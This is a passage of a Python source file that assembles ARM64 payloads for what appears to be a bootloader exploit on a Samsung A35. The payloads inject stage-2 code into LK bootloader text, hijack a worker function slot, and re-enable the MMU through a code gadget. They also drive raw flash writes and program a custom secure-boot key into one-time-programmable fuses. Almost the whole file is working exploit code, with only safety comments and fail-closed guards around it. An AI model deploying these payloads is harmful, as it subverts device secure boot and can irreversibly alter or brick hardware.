    mov x22, sp
    mov w23, #16
    bl send_frames
spin:
    b spin

civac_range:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo civac_range
    dsb sy
    ret
ivac_range:
    dc ivac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo ivac_range
    dsb sy
    ret
send_frames:
    stp x29, x30, [sp, #-0x10]!
    mov x29, sp
sf_loop:
    mov x0, x22
    mov w1, #8
    {_imm64('x9', tx_fn)}
    blr x9
    add x22, x22, #8
    subs w23, w23, #1
    b.ne sf_loop
    ldp x29, x30, [sp], #0x10
    ret
    """)


FLASH_OP_TABLE = 0xC8000000
FLASH_DATA_BASE = 0xC6000000
FLASH_VERIFY_BUF = 0xC7800000   # above the 0x24f2358-byte bundle at 0xc5300000
FLASH_SAVE_BUF = 0xC8100000
FLASH_OP_SIZE = 0x20


def stage2_flash_engine(op_table=FLASH_OP_TABLE, verify_buf=FLASH_VERIFY_BUF,
                        dev=0, tx_fn=0xF480FE9C, blk_bread=0xF4847BA0,
                        blk_bwrite=0xF4847D9C, observable=False):
    """MMU-on stage-2 flash engine driven by a RAM op table.

    Op table entries (0x20 bytes each, terminated by count==0):
      +0x00 u64 start   (512-byte sector)
      +0x08 u32 count   (BYTES; 0 = end of table)
      +0x0c u32 flags   (bit0 verify, bit1 read-only compare, bit2 save-read)
      +0x10 u64 data    (RAM buffer address)
      +0x18 u32 dev     (block device index, 0 = scsi0/mmc0)
      +0x1c u32 reserved

    Flags:
      bit2 = save-read: blk_bread(data, start, count), invalidate data (backup)
      bit1 = read-only compare: blk_bread(verify_buf, ...), compare with data
      else = blk_bwrite(data, start, count); if bit0, read back into verify_buf
             and compare byte-by-byte with data

    TX frames (8 bytes each):
      magic "S2FLASH!"
      per op: save-read -> [status]; read-only -> [status, mismatch];
              write -> [write_status, read_status, mismatch]
      final (all ops OK): [ops_done | (total_mismatch << 32)]
      FAIL CLOSED: on the first non-zero status or mismatch, streams
              "S2ABORT!" then [(failing_op_index << 32) | reason]
      (reason: 1 save-read status, 2 read-only status, 3 read-only mismatch,
       4 write status, 5 verify read status, 6 verify mismatch) and HALTS
      immediately - no further blk_bwrite calls.  Otherwise spins at end.
    All callee-saved x19..x28 preserved by subroutines.
    """
    tail = (f"""
    {_imm64('x9', STATUS_ADDR)}
    movz w10, #0x600d
    str w10, [x9]
    dc civac, x9
    dsb sy
    {REBOOT_TO_DOWNLOAD}
""" if observable else "    b .\n")
    abort_tail = (f"""
    {_imm64('x9', STATUS_ADDR)}
    movz w10, #0xdead
    str w10, [x9]
    lsl x10, x26, #32
    orr x10, x10, x28
    str x10, [x9, #8]
    dc civac, x9
    dsb sy
    {REBOOT_TO_DOWNLOAD}
""" if observable else "    b .\n")
    return BTI_JC + asm(f"""
    movz x9, #0xfe00
    movk x9, #0xe00f, lsl #16
    mov sp, x9
    {_imm64('x9', 0x214853414c463253)}
    bl send_frame
    {_imm64('x25', op_table)}
    mov w26, #0
    mov w27, #0
op_loop:
    ldr x19, [x25, #0x00]
    ldr w20, [x25, #0x08]
    ldr w21, [x25, #0x0c]
    ldr x22, [x25, #0x10]
    ldr w24, [x25, #0x18]
    cbz w20, op_done
    tbz w21, #2, not_save
    // save-read: blk_bread(data, dev, start, count); invalidate data
    mov x0, x22
    mov w1, w24
    mov x2, x19
    mov w3, w20
    {_imm64('x9', blk_bread)}
    blr x9
    mov x23, x0
    mov x9, x23
    bl send_frame
    cbnz w23, abort_save
    mov x9, x22
    add x10, x22, w20, uxtw
    bl ivac_range
    b op_next
abort_save:
    mov x28, #1
    b op_abort
not_save:
    tbz w21, #1, do_write
    // read-only compare
    {_imm64('x0', verify_buf)}
    mov w1, w24
    mov x2, x19
    mov w3, w20
    {_imm64('x9', blk_bread)}
    blr x9
    mov x23, x0
    {_imm64('x9', verify_buf)}
    add x10, x9, w20, uxtw
    bl ivac_range
    {_imm64('x9', verify_buf)}
    mov x10, x22
    mov w11, w20
    bl cmp_bytes
    mov x28, x0
    mov x9, x23
    bl send_frame
    mov x9, x28
    bl send_frame
    cbnz w23, abort_ro_status
    cbnz w28, abort_ro_mismatch
    b op_next
abort_ro_status:
    mov x28, #2
    b op_abort
abort_ro_mismatch:
    mov x28, #3
    b op_abort
do_write:
    mov x9, x22
    add x10, x22, w20, uxtw
    bl civac_range
    mov x0, x22
    mov w1, w24
    mov x2, x19
    mov w3, w20
    {_imm64('x9', blk_bwrite)}
    blr x9
    mov x23, x0
    mov x28, #0
    tbz w21, #0, op_report
    {_imm64('x0', verify_buf)}
    mov w1, w24
    mov x2, x19
    mov w3, w20
    {_imm64('x9', blk_bread)}
    blr x9
    mov x28, x0
    {_imm64('x9', verify_buf)}
    add x10, x9, w20, uxtw
    bl ivac_range
    {_imm64('x9', verify_buf)}
    mov x10, x22
    mov w11, w20
    bl cmp_bytes
    mov x19, x0
op_report:
    mov x9, x23
    bl send_frame
    mov x9, x28
    bl send_frame
    mov x9, x19
    bl send_frame
    cbnz w23, abort_write_status
    cbnz w28, abort_read_status
    cbnz w19, abort_mismatch
    add w27, w27, w19
op_next:
    add w26, w26, #1
    add x25, x25, #{FLASH_OP_SIZE}
    b op_loop
op_done:
    lsl x9, x27, #32
    orr x9, x9, x26
    bl send_frame
{tail}
abort_write_status:
    mov x28, #4
    b op_abort
abort_read_status:
    mov x28, #5
    b op_abort
abort_mismatch:
    mov x28, #6
op_abort:
    {_imm64('x9', 0x21544F4241323253)}   // "S2ABORT!"
    bl send_frame
    lsl x9, x26, #32
    orr x9, x9, x28
    bl send_frame
{abort_tail}

send_frame:
    stp x29, x30, [sp, #-0x10]!
    mov x29, sp
    str x9, [x29, #0x10]
    add x10, x29, #0x10
    dc civac, x10
    dsb sy
    mov x0, x10
    mov w1, #8
    {_imm64('x11', tx_fn)}
    blr x11
    ldp x29, x30, [sp], #0x10
    ret
civac_range:
    bic x11, x9, #0x3f
    add x12, x10, #0x3f
    bic x12, x12, #0x3f
civ_loop:
    dc civac, x11
    add x11, x11, #0x40
    cmp x11, x12
    b.lo civ_loop
    dsb sy
    ret
ivac_range:
    bic x11, x9, #0x3f
    add x12, x10, #0x3f
    bic x12, x12, #0x3f
ivac_loop:
    dc ivac, x11
    add x11, x11, #0x40
    cmp x11, x12
    b.lo ivac_loop
    dsb sy
    ret
cmp_bytes:
    mov w12, #0
cmp_loop:
    ldrb w13, [x9], #1
    ldrb w14, [x10], #1
    cmp w13, w14
    cset w15, ne
    add w12, w12, w15
    subs w11, w11, #1
    b.ne cmp_loop
    mov w0, w12
    ret
    """)


SMP_TEXT_DEST = TEXT_STAGE2_ADDR          # 0xf493c980
SMP_TEXT_VERIFY_ADDR = SMP_TEXT_DEST + 0x80  # 0xf493ca00
SMP_GETTER_SLOT = 0xF4F00690              # v3 SMP worker job getter


def smp_text_wrapper_code(marker_addr=0xF4F00400, value=0x1337C0DE):
    """BTI + PAC/BTI-compatible SMP getter wrapper for LK text."""
    return BTI_JC + smp_marker_wrapper_code(marker_addr, value)


def smp_text_verify_stage2(wrapper_addr=SMP_TEXT_DEST,
                           marker_addr=0xF4F00400,
                           slot=SMP_GETTER_SLOT,
                           tx_fn=0xF480FE9C, job=0xE0000400):
    """MMU-on verifier: call the text wrapper with the worker ABI, stream frames.

    Sets up a dummy job object at `job` with [job+0x28] = 0x1234, calls the
    text wrapper via `blr x9` (x0 = job, w1 = 0), then streams 7 x 8-byte
    frames through LK USB TX: "SMPTXT!", marker, SCTLR_EL1, DAIF, CurrentEL,
    w0 result (expect 0x1234), and [slot] (expect wrapper_addr).  Spins.
    """
    return BTI_JC + asm(f"""
    movz x9, #0xfe00
    movk x9, #0xe00f, lsl #16
    mov sp, x9
    {_imm64('x19', job)}
    movz w20, #0x1234
    str w20, [x19, #0x28]
    mov x0, x19
    mov w1, #0
    {_imm64('x9', wrapper_addr)}
    blr x9
    mov w20, w0
    {_imm64('x19', marker_addr)}
    add x22, sp, #0x00
    mov w23, #7
    {_imm64('x21', 0x2154584554504d53)}   // "SMPTEXT!"
    str x21, [sp, #0x00]
    ldr x21, [x19]
    str x21, [sp, #0x08]
    ldr x21, [x19, #8]
    str x21, [sp, #0x10]
    ldr x21, [x19, #0x10]
    str x21, [sp, #0x18]
    ldr x21, [x19, #0x18]
    str x21, [sp, #0x20]
    mov x21, x20
    str x21, [sp, #0x28]
    {_imm64('x21', slot)}
    ldr x21, [x21]
    str x21, [sp, #0x30]
    mov x20, sp
    add x21, sp, #0x40
    dc civac, x20
    add x20, sp, #0x40
    dc civac, x20
    dsb sy
    bl send_frames
spin:
    b spin
send_frames:
    stp x29, x30, [sp, #-0x10]!
    mov x29, sp
sf_loop:
    mov x0, x22
    mov w1, #8
    {_imm64('x9', tx_fn)}
    blr x9
    add x22, x22, #8
    subs w23, w23, #1
    b.ne sf_loop
    ldp x29, x30, [sp], #0x10
    ret
    """)


def text_smp_install_payload(wrapper, stage2, dest=SMP_TEXT_DEST,
                             stage2_addr=SMP_TEXT_VERIFY_ADDR,
                             slot=SMP_GETTER_SLOT,
                             payload_base=0xC5000000, blob_off=0x400):
    """MMU-off reply payload: install wrapper + stage2 into LK text and patch slot.

    Copies `wrapper` to `dest` and `stage2` to `stage2_addr`, writes `dest` to
    `[slot]`, cleans cache lines (text and slot), flushes I-cache/TLB, then
    re-enables the MMU via the 0xf481db4c gadget with x30 = `stage2_addr`.
    Both blobs are embedded at `payload_base + blob_off`.
    """
    src_w = payload_base + blob_off
    src_s = src_w + len(wrapper)
    blobs = wrapper + stage2
    code = asm(f"""
    {_imm64('x19', src_w)}
    {_imm64('x20', dest)}
    mov w21, #{len(wrapper)}
copy_w:
    ldrb w22, [x19], #1
    strb w22, [x20], #1
    subs w21, w21, #1
    b.ne copy_w
    {_imm64('x19', src_s)}
    {_imm64('x20', stage2_addr)}
    mov w21, #{len(stage2)}
copy_s:
    ldrb w22, [x19], #1
    strb w22, [x20], #1
    subs w21, w21, #1
    b.ne copy_s
    {_imm64('x20', slot)}
    {_imm64('x21', dest)}
    str x21, [x20]
    dc civac, x20
    {_imm64('x20', dest)}
    add x23, x20, #0x100
clean:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x23
    b.lo clean
    dsb sy
    ic ialluis
    dsb ish
    isb
    tlbi vmalle1is
    dsb ish
    isb
    {_imm64('x30', stage2_addr)}
    movz x9, #0xdb4c
    movk x9, #0xf481, lsl #16
    br x9
spin:
    b spin
    """)
    if len(code) > blob_off:
        raise ValueError("writer code overlaps the embedded blobs")
    return code + bytes(blob_off - len(code)) + blobs


def stage2_dev_probe(reads=((0, 0x14000), (1, 0), (4, 0), (4, 0x4000)),
                     buf=0xC5400000, count=0x200,
                     tx_fn=0xF480FE9C, blk_bread=0xF4847BA0):
    """MMU-on stage-2 read-only probe of multiple (dev, start) pairs.

    For each `(dev, start)` calls `blk_bread(buf, dev, start, count)`, then
    streams 5 frames: status (u64) and buf[0:32] as 4 qwords.  Prefixed with
    one `"S2DEVS!!"` frame.  Finally spins.
    """
    magic = 0x2121535645443253
    lines = [
        "    movz x9, #0xfe00",
        "    movk x9, #0xe00f, lsl #16",
        "    mov sp, x9",
        _imm64("x21", magic),
        "    str x21, [sp, #0]",
        "    mov x20, sp",
        "    dc civac, x20",
        "    dsb sy",
        "    mov x22, sp",
        "    mov w23, #1",
        "    bl send_frames",
    ]
    for dev, start in reads:
        lines += [
            _imm64("x0", buf),
            f"    mov w1, #{dev}",
            _imm64("x2", start),
            f"    mov w3, #{count}",
            _imm64("x9", blk_bread),
            "    blr x9",
            "    str w0, [sp, #0]",
            "    str wzr, [sp, #4]",
            _imm64("x20", buf),
            "    dc ivac, x20",
            "    dsb sy",
            "    ldr x10, [x20]",
            "    str x10, [sp, #8]",
            "    ldr x10, [x20, #8]",
            "    str x10, [sp, #0x10]",
            "    ldr x10, [x20, #0x10]",
            "    str x10, [sp, #0x18]",
            "    ldr x10, [x20, #0x18]",
            "    str x10, [sp, #0x20]",
            "    mov x20, sp",
            "    add x21, sp, #0x40",
            "    dc civac, x20",
            "    add x20, sp, #0x40",
            "    dc civac, x20",
            "    dsb sy",
            "    mov x22, sp",
            "    mov w23, #5",
            "    bl send_frames",
        ]
    lines += [
        "spin:",
        "    b spin",
        "send_frames:",
        "    stp x29, x30, [sp, #-0x10]!",
        "    mov x29, sp",
        "sf_loop:",
        "    mov x0, x22",
        "    mov w1, #8",
        _imm64("x9", tx_fn),
        "    blr x9",
        "    add x22, x22, #8",
        "    subs w23, w23, #1",
        "    b.ne sf_loop",
        "    ldp x29, x30, [sp], #0x10",
        "    ret",
    ]
    return BTI_JC + asm("\n".join(lines))


LIVE_ID_VERSION_ADDR = 0xF49544FD   # "A356EXXUBEZJ2" in LK rodata (phys==virt)
LIVE_ID_SMC = 0xC2001014
LIVE_ID_MAGIC = 0x214C464552504449  # "IDPREFL!"


def a35_fuse_smc_sequence(smc=LIVE_ID_SMC, otp=0xE0002000,
                          status=0xE0003000):
    """A35-correct KEY2 SMC ordering payload (for mocked-EL3 Unicorn only).

    From A35 LK's `[OTP]` string → SMC mapping (`docs/A35_KEY2_ABI.md`):
      0x1   ROM_SECURE_BOOT_KEY program (x2 = 0xa0-byte otp_data)
      0x2   USE_ROM_SEC_BOOT_KEY program (enable)
      0x100 ROM_SECURE_BOOT_KEY check (w8 = 0x00030213)
      0x101 USE_ROM_SEC_BOOT_KEY read
    NEVER run on hardware: mocked-EL3 Unicorn validation only.
    """
    return asm(f"""
    {_imm64('x19', status)}
    {_imm64('x20', smc)}
    {_imm64('x21', otp)}
    mov w1, #0x1
    mov x0, x20
    mov x2, x21
    mov x3, xzr
    smc #0
    str x0, [x19]
    mov w1, #0x2
    mov x0, x20
    mov x2, xzr
    mov x3, xzr
    smc #0
    str x0, [x19, #8]
    {_imm64('x8', 0x00030213)}
    mov w1, #0x100
    mov x0, x20
    mov x2, xzr
    mov x3, xzr
    smc #0
    str x0, [x19, #0x10]
    mov w1, #0x101
    mov x0, x20
    mov x2, xzr
    mov x3, xzr
    smc #0
    str x0, [x19, #0x18]
spin:
    b spin
    """)


def fuse_smc_sequence(smc=LIVE_ID_SMC, otp=0xE0002000,
                      status=0xE0003000):
    """Single-session fuse ordering payload for Unicorn emulation only.

    Issues SMC 0x16 (write KEY2 using otp_data at `otp`), then 0x17 (enable),
    then 0x101 (post-fuse observable readback), storing returns at `status`,
    +8, +16.  Ends in a self-branch (emulator stops at that address).
    NEVER run on hardware: this is for mocked-EL3 Unicorn tests.
    """
    return asm(f"""
    {_imm64('x19', status)}
    {_imm64('x20', smc)}
    {_imm64('x21', otp)}
    mov w1, #0x16
    mov x0, x20
    mov x2, x21
    mov x3, xzr
    smc #0
    str x0, [x19]
    mov w1, #0x17
    mov x0, x20
    mov x2, xzr
    mov x3, xzr
    smc #0
    str x0, [x19, #8]
    mov w1, #0x101
    mov x0, x20
    mov x2, xzr
    mov x3, xzr
    smc #0
    str x0, [x19, #0x10]
spin:
    b spin
    """)


# Selectors A35 LK itself calls with x2=x3=0 (zero-argument / read-only),
# excluding 0x1003 (OTP_SW_BLOCK enable).  Safe for read-only fingerprinting.
OTP_READ_SELECTORS = (0x15, 0x1F, 0x100, 0x101, 0x102, 0x105, 0x106, 0x108,
                      0x109, 0x10D, 0x10E, 0x10F, 0x110, 0x112, 0x113, 0x114,
                      0x11D, 0xF0000)


def otp_read_payload(selectors=OTP_READ_SELECTORS, smc=LIVE_ID_SMC,
                     tx_fn=0xF480FE9C):
    """MMU-off read-only OTP fingerprint payload (Unicorn + safe hardware).

    Calls `smc #0` with x0=`smc`, w1=selector, x2=0, x3=0 for each selector
    in `selectors` (must be zero-argument reads classified from A35 LK), then
    streams 1 + 4*len(selectors) frames: "OTPFPRNT!" followed by (x0,x1,x2,x3)
    per selector.  No DRAM pointer is passed to EL3; no OTP write is possible.
    Ends in `b spin`.
    """
    lines = [
        "    movz x9, #0xfe00",
        "    movk x9, #0xe00f, lsl #16",
        "    mov sp, x9",
        _imm64("x19", 0x544E52504650544F),  # "OTPFPRNT!"
        "    str x19, [sp, #0]",
    ]
    for i, item in enumerate(selectors):
        sel, x2 = item if isinstance(item, tuple) else (item, 0)
        off = 8 + 32 * i
        lines += [
            _imm64("x0", smc),
            f"    mov w1, #{sel:#x}",
            _imm64("x2", x2) if x2 else "    mov x2, xzr",
            "    mov x3, xzr",
            "    dsb sy",
            "    smc #0",
            f"    str x0, [sp, #{off:#x}]",
            f"    str x1, [sp, #{off + 8:#x}]",
            f"    str x2, [sp, #{off + 0x10:#x}]",
            f"    str x3, [sp, #{off + 0x18:#x}]",
        ]
    lines += [
        "    mov x20, sp",
        f"    add x21, sp, #{((8 + 32 * len(selectors) + 0x3F) & ~0x3F):#x}",
        "clean:",
        "    dc civac, x20",
        "    add x20, x20, #0x40",
        "    cmp x20, x21",
        "    b.lo clean",
        "    dsb sy",
        "    mov x22, sp",
        f"    mov w23, #{1 + 4 * len(selectors)}",
        "    bl send_frames",
        "spin:",
        "    b spin",
        "send_frames:",
        "    stp x29, x30, [sp, #-0x10]!",
        "    mov x29, sp",
        "sf_loop:",
        "    mov x0, x22",
        "    mov w1, #8",
        _imm64("x9", tx_fn),
        "    blr x9",
        "    add x22, x22, #8",
        "    subs w23, w23, #1",
        "    b.ne sf_loop",
        "    ldp x29, x30, [sp], #0x10",
        "    ret",
    ]
    return asm("\n".join(lines))


def live_identity_payload(version_addr=LIVE_ID_VERSION_ADDR,
                          smc=LIVE_ID_SMC, tx_fn=0xF480FE9C):
    """Read-only live identity payload (MMU-off EL1 reply context).

    Calls read-only OTP selectors 0x101/0x112/0x113 (SMC 0xc2001014 with
    x2=x3=0, no writes) and reads 16 bytes of LK's build-version string from
    `version_addr`.  Streams 6 x 8-byte frames: "IDPREFL!", 3 OTP returns,
    version[0:8], version[8:16].  Then spins.  No OTP or flash writes.
    """
    return asm(f"""
    movz x9, #0xfe00
    movk x9, #0xe00f, lsl #16
    mov sp, x9
    {_imm64('x19', LIVE_ID_MAGIC)}
    str x19, [sp, #0]
    {_imm64('x0', smc)}
    mov w1, #0x101
    mov x2, xzr
    mov x3, xzr
    smc #0
    mov x10, x0
    {_imm64('x0', smc)}
    mov w1, #0x112
    mov x2, xzr
    mov x3, xzr
    smc #0
    mov x11, x0
    {_imm64('x0', smc)}
    mov w1, #0x113
    mov x2, xzr
    mov x3, xzr
    smc #0
    mov x12, x0
    {_imm64('x21', version_addr)}
    add x22, sp, #0x20
    mov w20, #16
ver_loop:
    ldrb w16, [x21], #1
    strb w16, [x22], #1
    subs w20, w20, #1
    b.ne ver_loop
    str x10, [sp, #8]
    str x11, [sp, #0x10]
    str x12, [sp, #0x18]
    mov x20, sp
    add x21, sp, #0x40
clean:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x21
    b.lo clean
    dsb sy
    mov x22, sp
    mov w23, #6
    bl send_frames
spin:
    b spin
send_frames:
    stp x29, x30, [sp, #-0x10]!
    mov x29, sp
sf_loop:
    mov x0, x22
    mov w1, #8
    {_imm64('x9', tx_fn)}
    blr x9
    add x22, x22, #8
    subs w23, w23, #1
    b.ne sf_loop
    ldp x29, x30, [sp], #0x10
    ret
    """)


def stage2_stage_verify(bundle=0xC5300000, bundle_len=0x24F2358,
                        ops=0xC8000000, ops_len=0x1A0,
                        tx_fn=0xF480FE9C):
    """MMU-on READ-ONLY stage-2: FNV32 of staged bundle and op table in RAM.

    Streams 5 x 8-byte frames: "S2STGOK!", fnv_bundle, fnv_ops, bundle_len,
    ops_len, then spins.  Makes NO block-I/O or OTP calls.
    """
    return BTI_JC + asm(f"""
    movz x9, #0xfe00
    movk x9, #0xe00f, lsl #16
    mov sp, x9
    {_imm64('x19', 0x214B4F4754533253)}   // "S2STGOK!"
    str x19, [sp, #0x00]
    {_imm64('x19', bundle_len)}
    str x19, [sp, #0x18]
    {_imm64('x19', ops_len)}
    str x19, [sp, #0x20]
    {_imm64('x20', bundle)}
    {_imm64('x21', bundle + bundle_len)}
    bl fnv_bytes
    str w22, [sp, #0x08]
    str wzr, [sp, #0x0c]
    {_imm64('x20', ops)}
    {_imm64('x21', ops + ops_len)}
    bl fnv_bytes
    str w22, [sp, #0x10]
    str wzr, [sp, #0x14]
    mov x20, sp
    dc civac, x20
    dsb sy
    mov x22, sp
    mov w23, #5
    bl send_frames
spin:
    b spin
fnv_bytes:
    movz w22, #0x9dc5
    movk w22, #0x811c, lsl #16
fnv_loop:
    ldrb w23, [x20], #1
    eor w22, w22, w23
    movz w24, #0x0193
    movk w24, #0x0100, lsl #16
    mul w22, w22, w24
    cmp x20, x21
    b.lo fnv_loop
    ret
send_frames:
    stp x29, x30, [sp, #-0x10]!
    mov x29, sp
sf_loop:
    mov x0, x22
    mov w1, #8
    {_imm64('x9', tx_fn)}
    blr x9
    add x22, x22, #8
    subs w23, w23, #1
    b.ne sf_loop
    ldp x29, x30, [sp], #0x10
    ret
    """)


def a35_fuse_flash_writer(stage2, otp=0xE0002000, dest=TEXT_STAGE2_ADDR,
                          payload_base=0xC5000000, blob_off=None,
                          tx_fn=0xF480FE9C, smc=LIVE_ID_SMC, observable=False,
                          bank2=False):
    """MMU-off A35 fuse + MMU-on flash engine launcher (opt-in armed path).

    Copies `stage2` (the MMU-on flash engine) into LK text padding, runs the
    fuse SMCs, streams their two status frames, then enables the MMU through
    0xf481db4c with x30=dest so the MMU-on flash engine runs with the staged
    op table.

    bank2=False (bank 1 / Samsung's fused key — dead end on retail):
        0x1 program with `otp`, 0x2 enable.
    bank2=True (blank customer bank — the intended target):
        read-only guard 0x114 CHECK (expect 0x30214 NOT_FUSED), 0x115 USE=0,
        0x116 BAN=0, then 0x16 program with `otp`, 0x17 enable.  Any failed
        guard aborts before the first write SMC.

    Only for an explicitly opted-in run on an expendable device.
    """
    if blob_off is None:
        blob_off = 0x800 if observable else 0x400
    src = payload_base + blob_off
    n = len(stage2)
    align = (n + 0x3F) & ~0x3F
    # Observable (sacrificial-device) variant writes progress/SMC status to
    # 0xE0003000 and warm-resets into Download Mode instead of silently halting,
    # so the host can read the mailbox, OTP selectors and partition hashes.
    prog1 = (f"{_imm64('x9', STATUS_ADDR)}\n    movz w10, #0x1\n"
             "    str w10, [x9]\n    dc civac, x9\n    dsb sy\n") if observable else ""
    prog2 = (f"{_imm64('x9', STATUS_ADDR)}\n    movz w10, #0x2\n"
             "    str w10, [x9]\n    dc civac, x9\n    dsb sy\n") if observable else ""
    err1 = (f"{_imm64('x9', STATUS_ADDR)}\n    movz w10, #0xdead\n"
            "    str w10, [x9]\n    str x19, [x9, #8]\n"
            f"    dc civac, x9\n    dsb sy\n{REBOOT_TO_DOWNLOAD}") if observable else "    b ."
    err2 = (f"{_imm64('x9', STATUS_ADDR)}\n    movz w10, #0xdead\n"
            "    str w10, [x9]\n    str x19, [x9, #0x10]\n"
            f"    dc civac, x9\n    dsb sy\n{REBOOT_TO_DOWNLOAD}") if observable else "    b ."
    fuse_prog_comment = ("// SMC 0x16: W_ROM_SEC_BOOT_KEY2"
                         if bank2 else "// SMC 0x1: ROM_SECURE_BOOT_KEY program")
    # Read-only fail-closed guard for bank 2: never reach 0x16 unless the bank
    # is genuinely blank (NOT_FUSED, USE=0, BAN=0) at the moment of arming.
    bank2_guard = f"""
    {_imm64('x0', smc)}
    mov w1, #0x114
    {_imm64('x2', otp)}
    mov x3, xzr
    dsb sy
    smc #0
    {_imm64('x9', 0x30214)}
    cmp x0, x9
    b.ne fuse_err1
    {_imm64('x0', smc)}
    mov w1, #0x115
    mov x2, xzr
    mov x3, xzr
    dsb sy
    smc #0
    cbnz x0, fuse_err1
    cbnz x2, fuse_err1
    {_imm64('x0', smc)}
    mov w1, #0x116
    mov x2, xzr
    mov x3, xzr
    dsb sy
    smc #0
    cbnz x0, fuse_err1
    cbnz x2, fuse_err1
    """
    code = asm(f"""
    movz x9, #0xfe00
    movk x9, #0xe00f, lsl #16
    mov sp, x9
    {_imm64('x19', src)}
    {_imm64('x20', dest)}
    mov w21, #{n}
copy_loop:
    ldrb w22, [x19], #1
    strb w22, [x20], #1
    subs w21, w21, #1
    b.ne copy_loop
{bank2_guard if bank2 else ''}    // fuse program: bank2=0x16, bank1=0x1 (x2 = &otp_data, 0xa0 bytes)
{prog1}    {fuse_prog_comment}
    {_imm64('x0', smc)}
    mov w1, #{0x16 if bank2 else 0x1}
    {_imm64('x2', otp)}
    mov x3, xzr
    dsb sy
    smc #0
    mov x19, x0
    mov x0, sp
    str x19, [sp]
    mov x20, sp
    dc civac, x20
    dsb sy
    mov x0, sp
    mov w1, #8
    {_imm64('x9', tx_fn)}
    blr x9
    cbnz w19, fuse_err1
{prog2}    // fuse enable: bank2=0x17, bank1=0x2
    {_imm64('x0', smc)}
    mov w1, #{0x17 if bank2 else 0x2}
    mov x2, xzr
    mov x3, xzr
    dsb sy
    smc #0
    mov x19, x0
    str x19, [sp]
    mov x20, sp
    dc civac, x20
    dsb sy
    mov x0, sp
    mov w1, #8
    {_imm64('x9', tx_fn)}
    blr x9
    cbnz w19, fuse_err2
    // clean stage-2 text, flush I-cache/TLB, re-enable MMU into dest
    {_imm64('x20', dest)}
    add x23, x20, #{align:#x}
clean:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x23
    b.lo clean
    dsb sy
    ic ialluis
    dsb ish
    isb
    tlbi vmalle1is
    dsb ish
    isb
    {_imm64('x30', dest)}
    movz x9, #0xdb4c
    movk x9, #0xf481, lsl #16
    br x9
fuse_err1:
{err1}
fuse_err2:
{err2}
    """)
    if len(code) > blob_off:
        raise ValueError("writer code overlaps the embedded stage-2 blob")
    return code + bytes(blob_off - len(code)) + stage2


def bl0_hmac_check(fld=0xC5400000, key=0xE0002000, pub=0xE0002100,
                   result=0xE0003000, hook=0xF480FE00, tx_fn=0xF480FE9C):
    """ARM64 BL0-style KEY2 HMAC check on `fld.bin` (Unicorn + crypto hook).

    Computes footer = (u32[fld] * 512) - 0x938, calls `hook` to compute
    HMAC-SHA512(KEY2, st1_pub[:136])[:32] into `result`, compares it with the
    32-byte footer HMAC at footer+1812, and TXs one u64 frame (1 = match).
    """
    return asm(f"""
    movz x9, #0xfe00
    movk x9, #0xe00f, lsl #16
    mov sp, x9
    {_imm64('x19', fld)}
    ldr w20, [x19]
    mov x21, #0x200
    mul w20, w20, w21
    movz x22, #0x938
    sub x20, x20, x22
    add x22, x19, x20
    add x23, x22, #1812
    {_imm64('x0', pub)}
    mov w1, #136
    {_imm64('x2', key)}
    {_imm64('x3', result)}
    {_imm64('x9', hook)}
    blr x9
    {_imm64('x24', result)}
    mov w25, #32
    mov w26, #1
cmp_loop:
    ldrb w27, [x24], #1
    ldrb w28, [x23], #1
    cmp w27, w28
    cset w29, eq
    and w26, w26, w29
    subs w25, w25, #1
    b.ne cmp_loop
    str x26, [sp]
    mov x0, sp
    mov w1, #8
    {_imm64('x9', tx_fn)}
    blr x9
spin:
    b spin
    """)


def text_stage_payload(stage2, dest=TEXT_STAGE2_ADDR, payload_base=0xC5000000,
                       blob_off=0x400):
    """MMU-off reply payload: copy `stage2` into LK text, clean caches, enable
    the MMU via the MMU_ENABLE gadget (0xf481db4c) and jump to the stage-2.

    The stage-2 blob is embedded at `payload_base + blob_off`.
    """
    src = payload_base + blob_off
    n = len(stage2)
    align = (n + 0x3F) & ~0x3F
    code = asm(f"""
    movz x19, #{src & 0xffff:#x}
    movk x19, #{(src >> 16) & 0xffff:#x}, lsl #16
    movz x20, #{dest & 0xffff:#x}
    movk x20, #{(dest >> 16) & 0xffff:#x}, lsl #16
    mov w21, #{n}
copy_loop:
    ldrb w22, [x19], #1
    strb w22, [x20], #1
    subs w21, w21, #1
    b.ne copy_loop
    movz x20, #{dest & 0xffff:#x}
    movk x20, #{(dest >> 16) & 0xffff:#x}, lsl #16
    add x23, x20, #{align:#x}
clean_loop:
    dc civac, x20
    add x20, x20, #0x40
    cmp x20, x23
    b.lo clean_loop
    dsb sy
    ic ialluis
    dsb ish
    isb
    tlbi vmalle1is
    dsb ish
    isb
    movz x30, #{dest & 0xffff:#x}
    movk x30, #{(dest >> 16) & 0xffff:#x}, lsl #16
    movz x9, #0xdb4c
    movk x9, #0xf481, lsl #16
    br x9
spin:
    b spin
    """)
    if len(code) > blob_off:
        raise ValueError("writer code overlaps the embedded stage-2 blob")
    return code + bytes(blob_off - len(code)) + stage2


if __name__ == "__main__":
    for name in ("MARKER", "PROOF", "PARAM_DUMP", "PARAM_DUMP8", "FUSE_DEMO",
                 "OTP_SCAN", "BLK_WRITE", "BLK_READ", "OTP_STATE"):
        code = asm(globals()[name])
        print(f"{name}: {len(code)} bytes")
        print(code.hex())
